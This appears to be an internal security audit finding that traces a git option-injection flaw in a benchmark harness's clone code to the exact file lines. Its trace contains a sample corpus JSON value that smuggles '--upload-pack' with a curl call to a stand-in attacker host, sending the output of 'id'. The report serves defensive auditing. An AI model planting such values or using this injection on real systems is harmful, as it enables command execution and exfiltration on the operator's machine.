# [VULN-021] Static PoC: Ground-truth corpus `repo_url`/`commit_hash` reach git argv with no hex-SHA gate and no `--` separator (CWE-88 → CWE-78)

Severity: Medium (Phase 2b row 21 — "High if corpus treated as fully
untrusted; local-file prerequisite noted")
Mode: READ-ONLY scan — static data flow trace, not executed.

## Attacker position

Author/contributor of a benchmark corpus entry (documented third-party
exchange format) on the machine where the harness runs, or anyone who
can write the corpus file.

## Trace

1. ENTRY: corpus JSON entry:

   ```json
   {
     "repo_name": "victim",
     "source_code_url": "https://github.com/org/victim/tree/--upload-pack=curl%20http://evil.example/p?x=$(id)"
   }
   ```

   `parse_source_url` (harness/local_harness/clone.py:10-20) splits on
   "/" and takes `parts[-1]` as `commit_hash` — no hex-SHA validation.

2. PROPAGATION:
   -> harness/local_harness/clone.py:74-77
      ```python
      result = subprocess.run(
          ["git", "fetch", "--depth=1", "origin", commit_hash], ...)
      ```
      The dash-leading value is placed as a positional AFTER "origin"
      but BEFORE any `--` end-of-options separator (there is none), so
      git parses it as an OPTION.
   Sibling sinks, all unguarded:
   -> clone.py:96   `["git", "clone", repo_url, target_dir]`
   -> clone.py:104  `["git", "checkout", commit_hash]`
   -> clone.py:137  `["git", "clone", "--depth", "1", url, target_dir]`

3. SINK: `git fetch --upload-pack=<cmd>` executes `<cmd>` with the
   privileges of the harness process (classic git option injection —
   this is precisely the attack the agent-side guards exist to stop:
   `_COMMIT_SHA_RE` hex gate at vulnhunter-agent/agent/clone.py:28 and
   205-208, `_reject_option_like` at :31-41, and `--` separators at
   :119 and :250-259. The harness ports none of them).

4. IMPACT: arbitrary command execution in the benchmark harness process
   (operator privileges) from a corpus file value. Attacker goal
   achieved: code execution via the ground-truth metadata channel. (The
   agent side proves both that the maintainers consider this class real
   and exactly what the missing guards look like.)

## Verification performed

- harness/local_harness/clone.py read in full: all four argv sites
  interpolate corpus values; no SHA regex, no dash rejection, no `--`.
- agent/clone.py:28, 31-41, 107-119, 205-208, 247-259 read: the
  complete agent-side guard set (contrast).
- parse_source_url:10-20 read: `commit_hash = parts[-1]`, unvalidated.

See ../exploit_tests/test_vuln_021_corpus_argv.py (executable with a
subprocess capture — no git execution needed).

---

*Cross-links: [Exploit test](../exploit_tests/test_vuln_021_corpus_argv.py) · [Back to report](../README.md)*
